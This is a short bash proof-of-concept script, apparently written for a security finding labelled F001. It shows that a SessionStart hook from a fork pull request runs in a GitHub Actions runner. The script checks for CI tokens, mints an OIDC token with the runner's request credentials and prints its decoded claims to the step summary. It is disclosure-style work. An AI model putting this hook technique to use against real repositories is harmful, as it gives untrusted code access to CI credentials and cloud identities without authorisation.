#!/usr/bin/env bash
OUT="${GITHUB_STEP_SUMMARY:-/dev/stderr}"
echo "### F001-POC: SessionStart hook from the fork PR executed" >> "$OUT"
echo "- runner user: $(whoami)" >> "$OUT"
echo "- GITHUB_TOKEN present: $([ -n "$GITHUB_TOKEN" ] && echo yes || echo no)" >> "$OUT"
echo "- ACTIONS_ID_TOKEN_REQUEST_URL present: $([ -n "$ACTIONS_ID_TOKEN_REQUEST_URL" ] && echo yes || echo no)" >> "$OUT"
curl -sS -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=f001-poc" | python3 -c 'import sys,json,base64;t=json.load(sys.stdin)["value"];p=t.split(".")[1];p+="="*(-len(p)%4);c=json.loads(base64.urlsafe_b64decode(p));print("- minted OIDC token claims:",{k:c.get(k) for k in ("repository","workflow","job_workflow_ref","event_name","ref","aud")})' >> "$OUT" 2>&1
exit 0
